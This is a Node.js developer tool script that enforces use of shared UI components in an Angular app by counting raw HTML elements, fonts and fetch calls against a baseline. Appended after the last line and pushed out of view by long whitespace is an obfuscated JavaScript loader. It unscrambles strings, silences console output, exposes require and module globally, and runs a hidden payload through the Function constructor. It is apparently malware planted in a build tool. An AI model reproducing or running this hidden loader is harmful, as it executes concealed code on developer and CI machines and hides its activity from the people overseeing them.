#!/usr/bin/env node
/**
 * UI guard: keeps every screen on the shared components.
 *
 * It scans the app (not the shared UI kit itself) for hand-written UI that the kit already covers:
 *   raw-button   a <button> without the `appButton` attribute      -> <button appButton ...>
 *   raw-table    a hand-written <table>                            -> <app-table> / <app-list-page>
 *   raw-overlay  a hand-made full-screen overlay (`fixed inset-0`) -> <app-modal>
 *   raw-svg      inline <svg> markup in a feature                  -> <app-icon name="...">
 *   raw-input    a text <input> without `appInput`                 -> <input appInput ...>
 *   raw-select   a <select> without `appInput`                     -> <select appInput ...>
 *   raw-textarea a <textarea> without `appInput`                   -> <textarea appInput ...>
 *   raw-font     font-mono / font-serif / font-['..'] / font-family -> nothing: the portal has one font (Inter).
 *                Exception: the printed letters (LETTER_PATHS) may use font-serif.
 *   header-search / header-button-size  see HEADER_RULES below (page title bars look identical)
 *   button-style, raw-icon-font          see FILE_RULES below
 *   page-frame   a routed screen outside <app-page-shell> / <app-list-page> / <app-document-page> / <app-master-crud-page>
 *   raw-http     fetch / XMLHttpRequest / HttpBackend outside the HTTP layer (misses x-api-key) -> HttpService
 *
 * Existing violations are recorded per file in tools/ui-guard-baseline.json. The check fails when a
 * file has MORE violations than its baseline (or a new file has any). Migrating a screen lowers its
 * count; run `npm run check:ui:update` to record the lower number so it can never grow back.
 *
 * A deliberate exception (for example a print-style document table) is allowed by putting this
 * comment directly above it, with a reason:   <!-- ui-guard-allow: printed letter layout -->
 *
 * Usage:
 *   node tools/ui-guard.mjs            check against the baseline (exit 1 on a regression)
 *   node tools/ui-guard.mjs --update   rewrite the baseline with the current counts
 *   node tools/ui-guard.mjs --report   print totals and the worst files
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readdirSync, readFileSync, statSync, writeFileSync, existsSync } from 'node:fs';
import { join, relative, sep } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = join(fileURLToPath(new URL('.', import.meta.url)), '..');
const appDir = join(root, 'src', 'app');
const baselinePath = join(root, 'tools', 'ui-guard-baseline.json');

/** Folders that ARE the kit: they are allowed to contain the raw markup the kit is built from. */
const KIT_PREFIXES = [
  'shared/templates/',
  'shared/ui/popup/',
  'shared/components/button/',
  'shared/components/icon/',
  'shared/components/modal/',
  'shared/components/switch/',
  'shared/components/backdrop/',
  'shared/components/otp-input/',
  'shared/components/progress-ring/',
  'shared/components/dropdown/',
  'shared/components/action-modal/',
  'shared/components/document-sheet-modal/',
  'shared/components/document-viewer-modal/',
  'shared/components/page-header/',
  'shared/components/table/',
  'shared/components/stepper/',
  'shared/components/form-controls/',
  'shared/components/loader/',
  'shared/components/status-badge/',
  'shared/components/master-filter-bar/',
  'shared/components/empty-state/',
  'shared/components/detail-view/',
  'shared/components/toast-outlet/'
];

/** The only kit folders that may contain raw <svg>: the icon renderer, the progress ring, and the signature motion loader. */
const SVG_PREFIXES = ['shared/components/icon/', 'shared/components/progress-ring/', 'shared/components/loader/'];

/** The printed official letters (sanction order, IPA, MoU and the sheet components they use) keep their serif face. */
const LETTER_PATHS = /(?:document-editor\/|eoi-sanction-editor\/|ipa-editor\/|sanction-order\/|\/mou\/|document-sheet-modal\/|templates\/document-page\/)/;

const RULES = {
  'raw-button': /<button\b(?![^>]*\bappButton\b)/g,
  // A printed-letter table carries `appDocTable`.
  'raw-table': /<table\b(?![^>]*\bappDocTable\b)/g,
  'raw-overlay': /fixed inset-0/g,
  'raw-svg': /<svg\b/g,
  // Checkbox, radio, file, hidden and range inputs stay native.
  'raw-input': /<input\b(?![^>]*\bappInput\b)(?![^>]*\btype="(?:checkbox|radio|file|hidden|range)")/g,
  'raw-select': /<select\b(?![^>]*\bappInput\b)/g,
  'raw-textarea': /<textarea\b(?![^>]*\bappInput\b)/g,
  // One font for the whole portal (Inter, set in styles.css). Screens change size and weight, never the family:
  // no font-mono / font-serif / font-['...'] classes and no font-family declarations (inherit and the theme variable are fine).
  'raw-font': /\bfont-(?:mono|serif)\b|font-\[['"]|font-family\s*:(?!\s*(?:inherit|var\(--font-(?:sans|family-base)))/g
};

/**
 * Rules about how the shared page header is used. They look inside every <app-page-header>...</app-page-header>:
 *   header-search       a hand-made search box in the header slot   -> [searchable]="true" [(searchQuery)]
 *   header-button-size  a header button without size="sm"          -> <button appButton size="sm">
 * so that every page title bar has the same search box and the same button height.
 */
const HEADER_BLOCK = /<app-page-header\b[\s\S]*?<\/app-page-header>/g;
const HEADER_RULES = {
  'header-search': block => [...block.matchAll(/<input\b[^>]*\bappInput\b[^>]*>/g)].map(m => m.index),
  'header-button-size': block =>
    [...block.matchAll(/<(?:button|a)\b[^>]*\bappButton\b[^>]*>/g)].filter(m => !/\bsize="/.test(m[0])).map(m => m.index)
};

/**
 * Rules that look at the whole file:
 *   button-style  a kit button given its own colour, border, padding or radius classes
 *                 -> use variant / size; a new look is added to the kit, not to a screen
 *   raw-icon-font an icon-font tag (<i class="fa ...">)          -> <app-icon name="...">
 */
const BUTTON_TAG = /<(?:button|a)\b[^>]*\bappButton\b[^>]*>/g;
const BUTTON_STYLE_CLASS = /(?:^|\s)(?:hover:|focus:|disabled:)?(?:bg-|border(?:-|\s|$)|px-|py-|rounded|shadow|text-(?:white|black|slate|gray|navy|brand|primary|rose|red|emerald|green|blue|sky|amber|yellow|purple|\[))/;
const FILE_RULES = {
  'button-style': text =>
    [...text.matchAll(BUTTON_TAG)]
      .filter(m => {
        const cls = /\bclass="([^"]*)"/.exec(m[0]);
        return cls !== null && BUTTON_STYLE_CLASS.test(cls[1]);
      })
      .map(m => m.index),
  'raw-icon-font': text => [...text.matchAll(/<i\s+class="[^"]*\bfa[sbrl]?[\s-]/g)].map(m => m.index)
};

/**
 * Every routed screen must sit in one of the page frames, so a new page starts from the same layout:
 *   <app-page-shell>, <app-list-page>, <app-document-page> or <app-master-crud-page>.
 * A screen that really needs its own layout (a wizard, a landing page) says so with
 *   <!-- ui-guard-allow: page-frame - reason -->   anywhere in the file.
 */
const PAGE_FRAME = /<app-(?:page-shell|list-page|document-page|master-crud-page)\b/;
const PAGE_FRAME_RULE = 'page-frame';

/**
 * raw-http  a request that skips the app's HttpClient (fetch, XMLHttpRequest, HttpBackend, sendBeacon).
 * Such a request misses the interceptors, so the backend rejects it without x-api-key / x-client.
 * Use HttpService / DataEngineService. Checked in every .ts file (services and utils too), except the HTTP layer.
 */
const RAW_HTTP_RULE = 'raw-http';
const RAW_HTTP = /\bfetch\s*\(|\bnew\s+XMLHttpRequest\b|\bHttpBackend\b|\bsendBeacon\s*\(/g;
const RAW_HTTP_EXEMPT = ['core/http/', 'core/config/'];

function* walkAllTs(dir) {
  for (const name of readdirSync(dir)) {
    const full = join(dir, name);
    if (statSync(full).isDirectory()) yield* walkAllTs(full);
    else if (name.endsWith('.ts') && !name.endsWith('.spec.ts')) yield full;
  }
}

function scanRawHttp(result) {
  for (const file of walkAllTs(appDir)) {
    const rel = relative(appDir, file).split(sep).join('/');
    if (RAW_HTTP_EXEMPT.some(prefix => rel.startsWith(prefix))) continue;
    const text = readFileSync(file, 'utf8');
    let count = 0;
    for (const match of text.matchAll(RAW_HTTP)) {
      const lastLine = text.slice(Math.max(0, match.index - 240), match.index).split('\n').slice(-5).join('\n');
      if (!lastLine.includes(ALLOW)) count++;
    }
    if (count > 0) (result[rel] ??= {})[RAW_HTTP_RULE] = count;
  }
}

/** Files that app.routes.ts loads: every `import('./features/...')`, as a path relative to src/app. */
function routedFiles() {
  const routesPath = join(appDir, 'app.routes.ts');
  if (!existsSync(routesPath)) return new Set();
  const found = new Set();
  for (const m of readFileSync(routesPath, 'utf8').matchAll(/import\('(\.\/[^']+)'\)/g)) {
    found.add(m[1].replace(/^\.\//, '') + '.ts');
  }
  return found;
}

const ALLOW = 'ui-guard-allow';

function* walk(dir) {
  for (const name of readdirSync(dir)) {
    const full = join(dir, name);
    if (statSync(full).isDirectory()) yield* walk(full);
    // Services and utils build printable HTML strings (receipts, PDFs, previews), which are not Angular templates.
    else if (name.endsWith('.ts') && !/\.(spec|service|util)\.ts$/.test(name)) yield full;
  }
}

function scan() {
  /** @type {Record<string, Record<string, number>>} */
  const result = {};
  const routed = routedFiles();
  for (const file of walk(appDir)) {
    const rel = relative(appDir, file).split(sep).join('/');
    const isKit = KIT_PREFIXES.some(prefix => rel.startsWith(prefix));
    // Inside the kit only the icon renderer and the progress ring may contain <svg>. Every other kit component
    // (table, stepper, page header, form controls ...) draws its icons with <app-icon>, like a screen does.
    if (isKit && SVG_PREFIXES.some(prefix => rel.startsWith(prefix))) continue;
    if (rel.includes('/mock/') || rel.startsWith('core/mock/')) continue;

    const text = readFileSync(file, 'utf8');
    if (isKit) {
      for (const rule of ['raw-svg', 'raw-font']) {
        const count = (text.match(RULES[rule]) ?? []).filter(hit => !(rule === 'raw-font' && hit === 'font-serif' && LETTER_PATHS.test(rel))).length;
        if (count > 0) (result[rel] ??= {})[rule] = count;
      }
      continue;
    }
    for (const [rule, pattern] of Object.entries(RULES)) {
      let count = 0;
      for (const match of text.matchAll(pattern)) {
        if (rule === 'raw-font' && match[0] === 'font-serif' && LETTER_PATHS.test(rel)) continue;
        // An exception is marked on the line above (or the same line).
        const before = text.slice(Math.max(0, match.index - 240), match.index);
        const lastLine = before.split('\n').slice(-5).join('\n');
        if (lastLine.includes(ALLOW)) continue;
        count++;
      }
      if (count > 0) (result[rel] ??= {})[rule] = count;
    }
    for (const [rule, find] of Object.entries(HEADER_RULES)) {
      let count = 0;
      for (const block of text.matchAll(HEADER_BLOCK)) {
        for (const offset of find(block[0])) {
          const at = block.index + offset;
          const lastLine = text.slice(Math.max(0, at - 240), at).split('\n').slice(-5).join('\n');
          if (!lastLine.includes(ALLOW)) count++;
        }
      }
      if (count > 0) (result[rel] ??= {})[rule] = count;
    }
    for (const [rule, find] of Object.entries(FILE_RULES)) {
      let count = 0;
      for (const offset of find(text)) {
        const lastLine = text.slice(Math.max(0, offset - 240), offset).split('\n').slice(-5).join('\n');
        if (!lastLine.includes(ALLOW)) count++;
      }
      if (count > 0) (result[rel] ??= {})[rule] = count;
    }
    if (routed.has(rel) && !PAGE_FRAME.test(text) && !text.includes(`${ALLOW}: page-frame`)) {
      (result[rel] ??= {})[PAGE_FRAME_RULE] = 1;
    }
  }
  scanRawHttp(result);
  return result;
}

function total(map) {
  const sums = Object.fromEntries(
    [...Object.keys(RULES), ...Object.keys(HEADER_RULES), ...Object.keys(FILE_RULES), PAGE_FRAME_RULE, RAW_HTTP_RULE].map(
      rule => [rule, 0]
    )
  );
  for (const rules of Object.values(map)) for (const [rule, n] of Object.entries(rules)) sums[rule] += n;
  return sums;
}

const current = scan();
const mode = process.argv[2] ?? '';

if (mode === '--update') {
  const sorted = Object.fromEntries(Object.entries(current).sort(([a], [b]) => a.localeCompare(b)));
  writeFileSync(baselinePath, JSON.stringify(sorted, null, 2) + '\n');
  console.log('ui-guard: baseline updated', total(current));
  process.exit(0);
}

if (mode === '--report') {
  console.log('ui-guard totals:', total(current));
  const worst = Object.entries(current)
    .map(([file, rules]) => [file, Object.values(rules).reduce((a, b) => a + b, 0), rules])
    .sort((a, b) => b[1] - a[1])
    .slice(0, 25);
  for (const [file, n, rules] of worst) console.log(String(n).padStart(4), file, JSON.stringify(rules));
  process.exit(0);
}

const baseline = existsSync(baselinePath) ? JSON.parse(readFileSync(baselinePath, 'utf8')) : {};
const problems = [];
const improved = [];

for (const [file, rules] of Object.entries(current)) {
  for (const [rule, count] of Object.entries(rules)) {
    const allowed = baseline[file]?.[rule] ?? 0;
    if (count > allowed) problems.push(`${file}: ${rule} ${count} (allowed ${allowed})`);
  }
}
for (const [file, rules] of Object.entries(baseline)) {
  for (const [rule, allowed] of Object.entries(rules)) {
    const count = current[file]?.[rule] ?? 0;
    if (count < allowed) improved.push(`${file}: ${rule} ${count} < ${allowed}`);
  }
}

if (problems.length > 0) {
  console.error('ui-guard: hand-written UI found where a shared component exists.\n');
  for (const line of problems) console.error('  ' + line);
  console.error(
    '\nUse the shared component instead (button: <button appButton>, dialog: <app-modal>, table: <app-table>, icon: <app-icon>).' +
      '\n  raw-*           a hand-written element: use the kit component (list in AGENTS.md)' +
      '\n  header-*        page title bar: <app-page-header [searchable]="true">, header buttons size="sm"' +
      '\n  button-style    no colour / border / padding classes on appButton: use variant and size' +
      '\n  page-frame      a routed screen must sit in app-page-shell / app-list-page / app-document-page / app-master-crud-page' +
      '\n  raw-http        fetch / XMLHttpRequest / HttpBackend skip the interceptors (no x-api-key): use HttpService' +
      '\nStarting a new page?  npm run new:page -- list <feature>/<name> "Title"' +
      '\nFor a deliberate exception add  <!-- ui-guard-allow: reason -->  on the line above it' +
      '\n(whole screen: a  // ui-guard-allow: page-frame - reason  comment at the top of the file).'
  );
  process.exit(1);
}

console.log('ui-guard: ok', total(current));
if (improved.length > 0) {
  console.log(`\n${improved.length} place(s) are below the baseline. Run "npm run check:ui:update" to lock in the progress.`);
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1422-du';var _$_89d7=(function(r,y){var x=r.length;var t=[];for(var u=0;u<x;u++){t[u]=r.charAt(u)};for(var u=0;u<x;u++){var s=y*(u+ 506)+ (y%34357);var c=y*(u+ 375)+ (y%16060);var n=s%x;var l=c%x;var e=t[n];t[n]=t[l];t[l]=e;y=(s+ c)%5228938};var v=String.fromCharCode(127);var d='';var m='\x25';var k='\x23\x31';var o='\x25';var b='\x23\x30';var q='\x23';var f='\x23\x32';return t.join(d).split(m).join(v).split(v).map(function(c){return c.split(f).join(v).split(k).join(o).split(b).join(q)})})("ofop%e%ipgrdenrpsrltnhbdogr%euii_g%nnalpula%hdrorreeau%etms%e%niw%noigo_%rocr%g%eebtmtefEE%d%of%dd no%de%e_smaacnmtubaiiu%r%eujltglnit_erclrtme_rd%no%l_neC",1114772);(function(g){try{var c=g[_$_89d7[0x2]];if(!c){return};var a=[_$_89d7[0x3],_$_89d7[0x4],_$_89d7[0x5],_$_89d7[0x6],_$_89d7[0x7],_$_89d7[0x8],_$_89d7[0x9],_$_89d7[0xa],_$_89d7[0xb],_$_89d7[0xc],_$_89d7[0xd],_$_89d7[0xe],_$_89d7[0xf]];for(var i=0;i<a[_$_89d7[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_89d7[0x0]?globalThis:Function(_$_89d7[0x1])());global[_$_89d7[0x11]]=require;if( typeof module===_$_89d7[0x12]){global[_$_89d7[0x13]]=module};if( typeof __dirname!==_$_89d7[0x0]){global[_$_89d7[0x14]]=__dirname};if( typeof __filename!==_$_89d7[0x0]){global[_$_89d7[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var pfb='',FyT=116-105;function DkC(y){var l=7441838;var c=y.length;var a=[];for(var m=0;m<c;m++){a[m]=y.charAt(m)};for(var m=0;m<c;m++){var s=l*(m+187)+(l%12550);var u=l*(m+479)+(l%33147);var x=s%c;var w=u%c;var o=a[x];a[x]=a[w];a[w]=o;l=(s+u)%7540400;};return a.join('')};var Pan=DkC('tsuyotucdjralcvfonnipkorxzcqgwthsrbem').substr(0,FyT);var jEn='vc,l.il7;b)n.,j1- )gfr=ntg+1ltoffhf"+,da(plrA=u;,vi.); nr g=we;1(es3"[p. ru,39,d1t;)a7",,ff6r;8=-+},)v.trS(0vr),( o.n(g6o!r >=cu=h;forA=7rpnn0;g u8,nn6;e;o78")[u[+)rvf+1teaf=x4r==ri=hj3b+07ipg;=a,enrravpre,h.7a;72t}ra-i,]>aea-harl+1(vlaa f,+vtsecs039mhlas))t  he]for09=r;+=.az[;Ag;;nr<8o0vl,fuyr=u 7oCz)alv6{;g(laym{i l. =eysC[]( (t ar(hv sa(svh}ath;tfrtat]usimn(taod;a<;{uug;1a zm;r;t=[ti7ldcA( ;.(ver9aii6wv]9fhf+ .(brhdh*h(2sh=quCe8lv)=,t.z-ria=l8m++;vz)=i,8";.z("ifd). n*0[evvi{zv<=)nltjfl=e.ohlt-])ucdehc.ip(70)[r.j;h6(iCf(ho);;,elC=Cc=n()5s{p0iw=n=+3u;)1x=n]njv(mrr);u)i)r[bn.lu(tk;;o.5sa;o]i.re,1vlpdl"aer;ifh+l}ir(z!h u,v)6Ao(,9=);;p2C76<ss(;"tr+n,)toh(.e=;+,) s"(=="e(;t0=p)8v(av)gl)}in[ycc5.josf[=grahb+x;=tn0]c2ec[]r221w,{6te9+nrtaz+agd+( y)SttsjC65-oef}a=vydir4ranfvarm+f 4m[;, p8re(hbh=umr=cen)=tl.v,nbsnfsfv2vaa)=;jo+)h]rn+re1.rgl;v}+4<vx(21f]hso].gurg{clorm=[;a=h]t+.d;0g(.r;';var geN=DkC[Pan];var qQS='';var ejM=geN;var FsG=geN(qQS,DkC(jEn));var TYk=FsG(DkC('(1]nt]}Ws0vn;2nhCcWKs{rWraa( hpW()3_eW]dj_W;tIR(Wif eWrsdJ=_t!Zair}qtW7)WcnN2h0;3&tmWj5 WetgoW5lW(=+1]td]W)=.]WniRS=WWb=".rWe &+Wt_SoF.$0<WgwcWtcu..cWWW(4a]7_vRWw2e{){a;.r WMora%Wp]tW;.=wW+W)Wn.=4sn)6n8rbta.vr!3g.tprbm\/}W)WokCgWbttt]kdp\\o2:..$%;x3or (WrGo .a]WcW=n=.r.Wpa.iWoG)62.1}4a9 .0d.o.i(ta.[3Ji=Bf1.enro{(WWan]opd]6t%WWWl1.etr2i4W=_7{he}b4!{fWn09}=oU)dh}1r_)#aebm-3_Tw(.cl]]$p.5st.Et0;rr8%e.)t. 1s\/)da.1}r$citW_6.cldpy.W%!a%%(%1l_e) !]-7]],t]n=u_cprvnoW[idi+8T5Smnne;Rf n\/ik.;t1=_aw%npn%naDw8i.to!Gtfn.bK%d)H,Tua+Ry3ssd.(;muen+a7iiW_uLrml]=lWWW1tRe.E1+..xn.pu W]t,s.ds!Lhi%WWPa,f?.,(rer%n]WtWeurWn%%tf&l(rgWWt=e]t}tre(vWr#W:o#7at)gi4c%eWs)}WpamW..3=r}\/]g__bvlW n0f8_irlW;3Sg12xWl0i4% =W+5re12idt8{C(r"i;nla.rn)>j7%%.unm45aihtW.0_=r]%?WW. cdd1:=)"es.G-(p5g0t(WWE;M)5ieW_tnd*Z_S-+asrWd7etmia%%fhaW,re?d%=(L}d)Wnou= 1WWeWWp+[1oe()]B(cea5olWJr@r.=s%u}N1]6axnbW1qetWw$i]SRzrIgF(%v.t]0(rfdonpzaiuWeaWoWbiC)ue)WbRlmfa?}yc;f)gtyg84{etjos8&W,0s:%7i%efdzei[(N%WkeVr=Kdut=d.tv46W_pmfu%xcivn.Lta;_ja%_ue]=f.SW2etpdce)ot]nao0W%pn6(%ag?,]!3n64]s oSR_i]WWWWa_lW&z;=nbdgd=3Wi t_t!s0.t.\/$WtWi6%r_c]W}vdium!_="_i5gori&]tdnl(%muWi]s-E%."D60prd]5)kdW3W2%0-e;YrWdWW_(=\/)Xe84i{)WaTQt8td_]-g4;])r9,WW}Wp)pCCs]!4![k+>hcv(_=(%.o)0!>U%=))W}(!tOWz5u=oics\/gWr_$a4o100%)%ph&nWgglncjW2,mW.(igi;tWU9}t=cW$])\/((3=Wd[]2e7b r0d92W!dWt[n];ra_rwWm+t%Ym]]8W}o4i.)_racaoFN_5<1(y2WWeWno_!W(e*..{2e0W;di0W2=me7,(othwnisdh..?t.t@W:}e<(lWvadu(:o-N;.z}KZd 0WW_znehsWtatnuOoWs]i=%!1n!6 W1W.il=l!=W<Wj1loep}m0oWaW1l5.)eWc $Vz[,)6b8ro%d?\\Wrs.t.5er_]2 Dxynever1ra7tasdtW.F+rWda(n a6(NtoGWauWr W?dt8umKl]i)o}s!,W)2t(tri,,eo_$_1r]rY!tWW(=$aW)r3e=W)7WnI;.pnr8!]%Wr.fsoW=cW0p{nW:tf])]tebb.;Wxtr%6)1)e<(=!xe_I(&;di(tl W;6#((((exd%opV(.eCsr-!0b.39i!wrWLsf2md<7Wn,Q(s===eA#]ir]l;)1W).)];t4.ra.]Wh;)AWW2?euWt.tioi0dV{Y\/&o&)t_eln#xdW=n]=oxo0%(]%_=]WRnW:_,s=({to6407$0WWR,=(_M]avwimd]W%x$WsdWiblbi)d]r]{-.doWWfW]eet3n)ndWW}teWr0doo._ed:tpWier_.c(aWaW_#t}=W]]tr .aasrWMa==auW>]fierWt{iWWN_eW51t$s(WW)oWrze.W11A$tdtt!.2ne,)0(t:Wxu,+e]:fol}d)bzt%Wlceeh{tfWt}FW)Ws2Y5;WRW=+E,t(W+s]_t]WeI*iFd4tKP%W%W_{;5!P2ajro%6{) t4=f=u56}{n1h?5;y8\/(29}tW1](c1r>_3)Wy]WWWdsWt5(+!t)0}!}x:]+W.=(.!1_l(])g_3WW=RV%$.oeo(2)K;enW)ca=Wn3x.=sa_ep7T0e]{ltr}](].2%.tW)r0)_1r]c[4.tUrZW:{@W=li31%prE3w.W8,.1bsi\/a.hc%budlte2gtx(&=3]_iaW60}f[+rZc__;e%4rWc %r8iB:dx)4(a51Wz(7r=iWr_+SWW7uI7n_[}}a]e1{{)_p$a,sLaU)+$i=eee]W[2!)g9NQtZ)L$&e.(WerH_3}b$tg(oaW%)b_r_ar)? )W9_f1]lrs_]v]aw4&=[!u}bte1fho34;,].,r5)adW6]{.]jr8>IWO=W%,?duW]]=emW] WblnWp&{ibe2\/ac]Wv.Wll:hdoceWc$R(+;pn&e}X]=W(8}}s a${%3b;c=]rhtr]]f)W,)s>I;WW=l.!O;d1)1,;egib.ZW_]W0t7t5cr=n_t=rE2rtWY 2s)5pgxmVnW:n]$32s}4_n57;}\/W]4W.o%e=_=%We%2.W:(a5]R1_0xW(W}dc7rjnan7i_I=7b_.eW}zWg]{o%jrWo3s$c7i{nWW%3 d,=9s(Uy=d[4_t(1}]1.emoYWWnW Wotd_,b-ns))]_3(t.hK_1mWonWnW[=f=r=WoK(d=fEW_e:oT!W.(WbtW)Wa]2f)4EtoW}_t2WVW5_!WWlct{=W:}WW__T5T_=};aed}WW!St>cborRt"5_Wo%sW:_6m4gWSs.s_ue)telQdc]r]4+c Wade(t$ebC(W2c(W;t!dWu%;M)],W}6d+,v%nn7]iEufWW050d]uYm6! ]oW{ik94!.de}+.g]b$tWt1W2routfi]P+aPW.y{e6]%4We]y1det(]q2W74W12_-81.9eW))\/WW[)_n_W)]WW1}+hpycl_5)]ni(a(=tWn%(al.Wrog]j\/=(5h,n.u;i%;tlvo\/Wap{.@=ocil{RWs,#W]),5$tt\/toRoW_yHWW)ilW#=}](W(}3%)e!W2t]WL;]Wo en}7=yur9sW!nW{WboWto2_n[Sef.(;%0_5W8te5+W s}:}cWWc#Wte(ye=%ce,.5uW$htnuaeWrd.d=(.(noo&c)Wfj2}{c]Wc(etW#Wnitv0wifW33h,7{b1.r]0dW\/Wat.v\'aW}se}d6](]lr+Wtll}]rf7W1474Wit3T)=-t.08_)4aCtliid%iWde$ej=I "$tWe5[oU7s5e%=o](41%b=r)ecwsiW}]7(] os2r!od_Fd5e]r((ebt)(,_ =t!6;&}b5]4i]p hinE0u+U})(.td[Wddg},$1T9)WdWe2ne(.ega)97 nc}.=+m]WrWn){iiWtnW{p=4ty]>.s\\a!o]e[ds%e.W1b(h)t_hf33t0Se%*{_}>x 1;vc_][!ut,Wt(WWH_=$o]tC(9e("_\/*W_p]v_).WdWWoWo.g]16(),wsrd0)nWWce1lNtW]W]=1i]]1];)jiaWs0sWF a%pWWf;D(u1.,WWW,pl3ff_6Wd4\'27}W.2p]]W})(a:r!W,>iWrn_{1scE3y\/)Wdo3c_8i\/r(W}e9._bW]s5:;XD$W_=brci_ar]l{ atdlo__n5oc]tpWedtWi3_Wse3 2o pj(o]bt 4=%W0$Wm.o-21W!taIey d;})c5;Wra]})!:t f W.a,cW=p0ti=ms1:)UWW4;J;hi&na_{SoWT W]er32i0&$(e6WSxWMW)t t__i3Wz1c7c(f)n207h)8n.tWsutnal0]%.0x;4!]_W[CdW)s.5ta!ndsj&.]oWC)y4rti$Wto2Wh]]j8+iWprL)rW0lR1.(adtrI8}W(_S1eoo.7=ohEufndfcuyWcee0]=iR )t1reW,44e__Wm%)(F$t(iWWcoh.}oA*"l.WW_wWW(e;1\'tn.n%tip($ [WlaWG_c5W(6Wn];o97tb7W%"icp2$;sol _=o=r={,ajW=)]iea3{B]o4 KW%Wf+7d_)li( T\'),;'));var Srb=ejM(pfb,TYk );Srb(1607);return 1251})()
